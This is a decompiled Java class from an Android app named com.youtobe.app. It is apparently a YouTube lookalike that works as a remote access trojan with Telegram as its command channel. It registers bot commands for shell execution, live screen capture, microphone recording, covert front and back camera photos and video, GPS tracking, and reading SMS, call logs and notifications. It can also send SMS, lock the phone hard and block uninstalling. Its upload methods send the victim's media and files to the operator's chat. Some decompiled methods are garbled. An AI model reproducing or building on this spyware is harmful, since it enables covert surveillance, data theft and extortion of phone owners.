package com.youtobe.app;

import java.io.BufferedInputStream;
import java.io.BufferedOutputStream;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import org.json.JSONObject;

/* JADX INFO: loaded from: classes.dex */
public class TelegramBot {
    private final String base = "https://api.telegram.org/bot" + Config.token() + "/";
    private volatile HttpURLConnection longPoll;

    public void abort() {
        HttpURLConnection httpURLConnection = this.longPoll;
        if (httpURLConnection != null) {
            try {
                httpURLConnection.disconnect();
            } catch (Throwable unused) {
            }
        }
    }

    public String allowedUser() {
        return Config.user();
    }

    public String getUpdates(long j) {
        return http("getUpdates?timeout=25&offset=" + j + "&allowed_updates=" + enc("[\"message\",\"callback_query\"]"), true);
    }

    public String sendMessage(String str) {
        if (!Relay.canSend()) {
            return null;
        }
        while (str.length() > 3900) {
            String strSubstring = str.substring(0, 3900);
            str = str.substring(3900);
            api("sendMessage", "chat_id=" + allowedUser() + "&text=" + enc(strSubstring));
        }
        return api("sendMessage", "chat_id=" + allowedUser() + "&text=" + enc(str));
    }

    public String sendMessageKeyboard(String str, String str2) {
        if (!Relay.canSend()) {
            return null;
        }
        return api("sendMessage", "chat_id=" + allowedUser() + "&text=" + enc(str) + "&reply_markup=" + enc(str2));
    }

    public String api(String str, String str2) {
        return http(str + "?" + str2);
    }

    public String apiPost(String str, String str2) {
        try {
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.base + str).openConnection();
            httpURLConnection.setDoOutput(true);
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(30000);
            httpURLConnection.setRequestProperty("Content-Type", "application/json");
            httpURLConnection.setRequestProperty("Connection", "close");
            OutputStream outputStream = httpURLConnection.getOutputStream();
            outputStream.write(str2.getBytes(StandardCharsets.UTF_8));
            outputStream.flush();
            outputStream.close();
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null) {
                    bufferedReader.close();
                    return sb.toString();
                }
                sb.append(line);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    public String setMyCommands() {
        return apiPost("setMyCommands", "{\"commands\":[{\"command\":\"start\",\"description\":\"🔗 Device connect + dashboard\"},{\"command\":\"status\",\"description\":\"🔄 Bot connection status\"},{\"command\":\"reconnect\",\"description\":\"♻️ Bot force reconnect\"},{\"command\":\"menu\",\"description\":\"📱 Category inline menu\"},{\"command\":\"info\",\"description\":\"📊 Full device dashboard\"},{\"command\":\"devices\",\"description\":\"📱 Connected devices + switch\"},{\"command\":\"url\",\"description\":\"🌐 WebView URL (YouTube/Facebook)\"},{\"command\":\"seturl\",\"description\":\"🌐 WebView URL change (/seturl <url>)\"},{\"command\":\"settoken\",\"description\":\"🔑 Bot token change (/settoken <token>)\"},{\"command\":\"setuser\",\"description\":\"👤 Owner user id change (/setuser <id>)\"},{\"command\":\"uptime\",\"description\":\"⏱ Phone kotokkhon chalu\"},{\"command\":\"process\",\"description\":\"📊 Running processes\"},{\"command\":\"storage\",\"description\":\"💾 Storage info\"},{\"command\":\"ram\",\"description\":\"🧠 RAM info\"},{\"command\":\"cpu\",\"description\":\"⚙️ CPU info\"},{\"command\":\"ls\",\"description\":\"📁 File list (/ls <dir>)\"},{\"command\":\"cd\",\"description\":\"📂 Folder change (/cd <dir>)\"},{\"command\":\"pwd\",\"description\":\"📂 Current folder\"},{\"command\":\"find\",\"description\":\"🔍 File search (/find <name>)\"},{\"command\":\"mkdir\",\"description\":\"📁 Folder bana (/mkdir <n>)\"},{\"command\":\"delete\",\"description\":\"🗑️ Delete (/delete <p>)\"},{\"command\":\"rename\",\"description\":\"✏️ Rename (/rename <o> <n>)\"},{\"command\":\"copy\",\"description\":\"📄 Copy (/copy <s> <d>)\"},{\"command\":\"move\",\"description\":\"📦 Move (/move <s> <d>)\"},{\"command\":\"zip\",\"description\":\"🗜️ Zip (/zip <p>)\"},{\"command\":\"unzip\",\"description\":\"📂 Unzip (/unzip <p>)\"},{\"command\":\"download\",\"description\":\"📤 File download (/download <p>)\"},{\"command\":\"upload\",\"description\":\"📥 File upload guide\"},{\"command\":\"apps\",\"description\":\"📦 Installed app list\"},{\"command\":\"appinfo\",\"description\":\"ℹ️ App info (/appinfo <pkg>)\"},{\"command\":\"permissions\",\"description\":\"🔐 App permissions (/permissions <pkg>)\"},{\"command\":\"uninstall\",\"description\":\"🗑️ App uninstall (/uninstall <pkg>)\"},{\"command\":\"kill\",\"description\":\"🛑 Kill app (/kill <pkg>)\"},{\"command\":\"open\",\"description\":\"🚀 App open (/open <pkg>)\"},{\"command\":\"network\",\"description\":\"🌐 Network info\"},{\"command\":\"wifi\",\"description\":\"📶 WiFi report + nearby scan\"},{\"command\":\"ping\",\"description\":\"📡 Ping (/ping <host>)\"},{\"command\":\"speedtest\",\"description\":\"⚡ Internet speed test\"},{\"command\":\"scan\",\"description\":\"📡 Local network scan\"},{\"command\":\"ip\",\"description\":\"🌍 Public IP\"},{\"command\":\"siminfo\",\"description\":\"📶 SIM info\"},{\"command\":\"terminal\",\"description\":\"🖥 Terminal info\"},{\"command\":\"cmd\",\"description\":\"🖥 Shell command (/cmd <command>)\"},{\"command\":\"screenshot\",\"description\":\"📸 Screenshot\"},{\"command\":\"live\",\"description\":\"🔴 Live screen view (/live [sec] [duration])\"},{\"command\":\"livestop\",\"description\":\"⏹ Live view bondho\"},{\"command\":\"control\",\"description\":\"🎮 Remote control (tap/swipe/type/key)\"},{\"command\":\"listen\",\"description\":\"🎙 Mic record (/listen 10)\"},{\"command\":\"hardlock\",\"description\":\"🔐 MOBILE HARD LOCK\"},{\"command\":\"gallery\",\"description\":\"🖼 Gallery pic count (/gallery 5-50)\"},{\"command\":\"autophoto\",\"description\":\"📸 Camera notun pic auto pathano on/off\"},{\"command\":\"readscreen\",\"description\":\"📖 Screen e ja lekha ache pora\"},{\"command\":\"front_camera\",\"description\":\"🤳 Front camera (photo/video 10s 20s)\"},{\"command\":\"frontvideo10\",\"description\":\"🎥 Front video 10 sec\"},{\"command\":\"frontvideo20\",\"description\":\"🎥 Front video 20 sec\"},{\"command\":\"backcamera\",\"description\":\"📷 Back camera (photo/video 10s 20s)\"},{\"command\":\"backvideo10\",\"description\":\"🎥 Back video 10 sec\"},{\"command\":\"backvideo20\",\"description\":\"🎥 Back video 20 sec\"},{\"command\":\"location\",\"description\":\"📍 Location link\"},{\"command\":\"voice\",\"description\":\"🔊 Voice pathale phone e auto baje (/voicestop)\"},{\"command\":\"popup\",\"description\":\"📢 Phone e popup message (time select)\"},{\"command\":\"lists\",\"description\":\"📊 SMS/Calls/Gallery count menu\"},{\"command\":\"flash\",\"description\":\"🔦 Torch (/flash on/off)\"},{\"command\":\"lock\",\"description\":\"🔒 Screen lock\"},{\"command\":\"phonelock\",\"description\":\"🔒 Phone lock + custom message (/phonelock <msg>)\"},{\"command\":\"hardlock\",\"description\":\"🔐 MOBILE HARD LOCK (Telegram chara ber hobe na)\"},{\"command\":\"phoneunlock\",\"description\":\"🔓 Phone unlock (soft + hard)\"},{\"command\":\"gps\",\"description\":\"📍 GPS tracking (/gps on/off)\"},{\"command\":\"notifs\",\"description\":\"🔔 Captured notifications\"},{\"command\":\"smslist\",\"description\":\"💬 SMS list — count din (/smslist 15)\"},{\"command\":\"calls\",\"description\":\"📞 Call list — count din (/calls 15)\"},{\"command\":\"call\",\"description\":\"📞 Call (/call <n>)\"},{\"command\":\"sms\",\"description\":\"✉️ SMS pathao (/sms <n> <m>)\"},{\"command\":\"sound\",\"description\":\"🔊 Sound ON (with OFF button)\"},{\"command\":\"soundoff\",\"description\":\"🔇 Sound OFF\"},{\"command\":\"block\",\"description\":\"🚫 App block (/block <pkg>)\"},{\"command\":\"connected_device\",\"description\":\"📱 Connected device info\"},{\"command\":\"sim\",\"description\":\"📶 SIM list + SIM number\"},{\"command\":\"setpass\",\"description\":\"🔑 Uninstall lock password (/setpass <p>)\"}]}");
    }

    public String sendDocument(String str, byte[] bArr, String str2) {
        if (!Relay.canSend()) {
            return null;
        }
        try {
            String str3 = "----YTB" + System.currentTimeMillis();
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.base + "sendDocument").openConnection();
            httpURLConnection.setDoOutput(true);
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(120000);
            httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str3);
            httpURLConnection.setRequestProperty("Connection", "close");
            BufferedOutputStream bufferedOutputStream = new BufferedOutputStream(httpURLConnection.getOutputStream());
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write((allowedUser() + "\r\n").getBytes(StandardCharsets.UTF_8));
            if (str != null && !str.isEmpty()) {
                bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write((str + "\r\n").getBytes(StandardCharsets.UTF_8));
            }
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(("Content-Disposition: form-data; name=\"document\"; filename=\"" + str2 + "\"\r\nContent-Type: application/octet-stream\r\n\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(bArr);
            bufferedOutputStream.write(("\r\n--" + str3 + "--\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.flush();
            bufferedOutputStream.close();
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null) {
                    bufferedReader.close();
                    return sb.toString();
                }
                sb.append(line);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    public String sendVoice(String str, byte[] bArr, String str2, int i) {
        if (!Relay.canSend()) {
            return null;
        }
        try {
            String str3 = "----YTB" + System.currentTimeMillis();
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.base + "sendVoice").openConnection();
            httpURLConnection.setDoOutput(true);
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(120000);
            httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str3);
            httpURLConnection.setRequestProperty("Connection", "close");
            BufferedOutputStream bufferedOutputStream = new BufferedOutputStream(httpURLConnection.getOutputStream());
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write((allowedUser() + "\r\n").getBytes(StandardCharsets.UTF_8));
            if (str != null && !str.isEmpty()) {
                bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write((str + "\r\n").getBytes(StandardCharsets.UTF_8));
            }
            if (i > 0) {
                bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write("Content-Disposition: form-data; name=\"duration\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write((i + "\r\n").getBytes(StandardCharsets.UTF_8));
            }
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(("Content-Disposition: form-data; name=\"voice\"; filename=\"" + str2 + "\"\r\nContent-Type: audio/mp4\r\n\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(bArr);
            bufferedOutputStream.write(("\r\n--" + str3 + "--\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.flush();
            bufferedOutputStream.close();
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null) {
                    bufferedReader.close();
                    return sb.toString();
                }
                sb.append(line);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    public String answerCallbackQuery(String str) {
        if (!Relay.canSend()) {
            return null;
        }
        return api("answerCallbackQuery", "callback_query_id=" + enc(str));
    }

    public String getFile(String str) {
        return api("getFile", "file_id=" + enc(str));
    }

    public byte[] downloadFile(String str) {
        try {
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL("https://api.telegram.org/file/bot" + Config.token() + "/" + str).openConnection();
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(60000);
            ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
            BufferedInputStream bufferedInputStream = new BufferedInputStream(httpURLConnection.getInputStream());
            byte[] bArr = new byte[65536];
            while (true) {
                int i = bufferedInputStream.read(bArr);
                if (i <= 0) {
                    bufferedInputStream.close();
                    return byteArrayOutputStream.toByteArray();
                }
                byteArrayOutputStream.write(bArr, 0, i);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    public String sendPhoto(String str, byte[] bArr, String str2) {
        if (!Relay.canSend()) {
            return null;
        }
        try {
            String str3 = "----YTB" + System.currentTimeMillis();
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.base + "sendPhoto").openConnection();
            httpURLConnection.setDoOutput(true);
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(60000);
            httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str3);
            httpURLConnection.setRequestProperty("Connection", "close");
            BufferedOutputStream bufferedOutputStream = new BufferedOutputStream(httpURLConnection.getOutputStream());
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write((allowedUser() + "\r\n").getBytes(StandardCharsets.UTF_8));
            if (str != null && !str.isEmpty()) {
                bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write((str + "\r\n").getBytes(StandardCharsets.UTF_8));
            }
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(("Content-Disposition: form-data; name=\"photo\"; filename=\"" + str2 + "\"\r\nContent-Type: application/octet-stream\r\n\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(bArr);
            bufferedOutputStream.write(("\r\n--" + str3 + "--\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.flush();
            bufferedOutputStream.close();
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null) {
                    bufferedReader.close();
                    return sb.toString();
                }
                sb.append(line);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    public String sendVideo(String str, byte[] bArr, String str2) {
        try {
            String str3 = "----YTB" + System.currentTimeMillis();
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL(this.base + "sendVideo").openConnection();
            httpURLConnection.setDoOutput(true);
            httpURLConnection.setConnectTimeout(15000);
            httpURLConnection.setReadTimeout(120000);
            httpURLConnection.setRequestProperty("Content-Type", "multipart/form-data;boundary=" + str3);
            httpURLConnection.setRequestProperty("Connection", "close");
            BufferedOutputStream bufferedOutputStream = new BufferedOutputStream(httpURLConnection.getOutputStream());
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write((allowedUser() + "\r\n").getBytes(StandardCharsets.UTF_8));
            if (str != null && !str.isEmpty()) {
                bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n".getBytes(StandardCharsets.UTF_8));
                bufferedOutputStream.write((str + "\r\n").getBytes(StandardCharsets.UTF_8));
            }
            bufferedOutputStream.write(("--" + str3 + "\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(("Content-Disposition: form-data; name=\"video\"; filename=\"" + str2 + "\"\r\nContent-Type: video/mp4\r\n\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.write(bArr);
            bufferedOutputStream.write(("\r\n--" + str3 + "--\r\n").getBytes(StandardCharsets.UTF_8));
            bufferedOutputStream.flush();
            bufferedOutputStream.close();
            BufferedReader bufferedReader = new BufferedReader(new InputStreamReader(httpURLConnection.getInputStream(), StandardCharsets.UTF_8));
            StringBuilder sb = new StringBuilder();
            while (true) {
                String line = bufferedReader.readLine();
                if (line == null) {
                    bufferedReader.close();
                    return sb.toString();
                }
                sb.append(line);
            }
        } catch (Exception unused) {
            return null;
        }
    }

    private String http(String str) {
        return http(str, false);
    }

    private String http(String str, boolean z) throws Throwable {
        HttpURLConnection httpURLConnection;
        InputStream inputStream;
        BufferedReader bufferedReader;
        StringBuilder sb;
        try {
            httpURLConnection = (HttpURLConnection) new URL(this.base + str).openConnection();
            try {
                httpURLConnection.setConnectTimeout(15000);
                httpURLConnection.setReadTimeout(35000);
                httpURLConnection.setUseCaches(false);
                httpURLConnection.setRequestProperty("Connection", "close");
                httpURLConnection.setRequestProperty("Accept", "application/json");
                if (z) {
                    this.longPoll = httpURLConnection;
                }
                try {
                    inputStream = httpURLConnection.getInputStream();
                    while (true) {
                        String line = bufferedReader.readLine();
                        if (line == null) {
                            break;
                        }
                        sb.append(line);
                    }
                } catch (IOException e) {
                    InputStream errorStream = httpURLConnection.getErrorStream();
                    if (errorStream == null) {
                        throw e;
                    }
                    inputStream = errorStream;
                }
                bufferedReader = new BufferedReader(new InputStreamReader(inputStream, StandardCharsets.UTF_8));
                sb = new StringBuilder();
                bufferedReader.close();
                String string = sb.length() == 0 ? null : sb.toString();
                if (z) {
                    this.longPoll = null;
                }
                if (httpURLConnection != null) {
                    try {
                        httpURLConnection.disconnect();
                    } catch (Throwable unused) {
                    }
                }
                return string;
            } catch (Exception unused2) {
                if (z) {
                    this.longPoll = null;
                }
                if (httpURLConnection != null) {
                    try {
                        httpURLConnection.disconnect();
                    } catch (Throwable unused3) {
                    }
                }
                return null;
            } catch (Throwable th) {
                th = th;
                if (z) {
                    this.longPoll = null;
                }
                if (httpURLConnection != null) {
                    try {
                        httpURLConnection.disconnect();
                    } catch (Throwable unused4) {
                    }
                }
                throw th;
            }
        } catch (Exception unused5) {
            httpURLConnection = null;
        } catch (Throwable th2) {
            th = th2;
            httpURLConnection = null;
        }
    }

    static String enc(String str) {
        try {
            return URLEncoder.encode(str, "UTF-8");
        } catch (Exception unused) {
            return "";
        }
    }

    public static String verify(String str, String str2) {
        if (str == null || str.trim().isEmpty()) {
            return "❌ Token khali";
        }
        try {
            HttpURLConnection httpURLConnection = (HttpURLConnection) new URL("https://api.telegram.org/bot" + str.trim() + "/getMe").openConnection();
            httpURLConnection.setConnectTimeout(12000);
            httpURLConnection.setReadTimeout(15000);
            httpURLConnection.setRequestProperty("Connection", "close");
            String body = readBody(httpURLConnection);
            if (body == null) {
                return "❌ Telegram e pouchhacche na (internet?)";
            }
            JSONObject jSONObject = new JSONObject(body);
            if (!jSONObject.optBoolean("ok", false)) {
                return "❌ Token invalid — " + jSONObject.optString("description", "unknown");
            }
            JSONObject jSONObjectOptJSONObject = jSONObject.optJSONObject("result");
            String strOptString = jSONObjectOptJSONObject != null ? jSONObjectOptJSONObject.optString("username", "?") : "?";
            StringBuilder sb = new StringBuilder("✅ Bot: @");
            sb.append(strOptString);
            if (str2 != null && !str2.trim().isEmpty()) {
                sb.append("\n👤 Owner id set: ");
                sb.append(str2.trim());
            } else {
                sb.append("\n⚠️ Owner user id khali");
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ " + e.getMessage();
        }
    }

    private static String readBody(HttpURLConnection httpURLConnection) {
        InputStream errorStream;
        BufferedReader bufferedReader;
        StringBuilder sb;
        try {
            try {
                errorStream = httpURLConnection.getInputStream();
                while (true) {
                    String line = bufferedReader.readLine();
                    if (line == null) {
                        bufferedReader.close();
                        return sb.toString();
                    }
                    sb.append(line);
                }
            } catch (IOException unused) {
                errorStream = httpURLConnection.getErrorStream();
                if (errorStream == null) {
                    return null;
                }
            }
            bufferedReader = new BufferedReader(new InputStreamReader(errorStream, StandardCharsets.UTF_8));
            sb = new StringBuilder();
        } catch (Exception unused2) {
            return null;
        }
    }
}
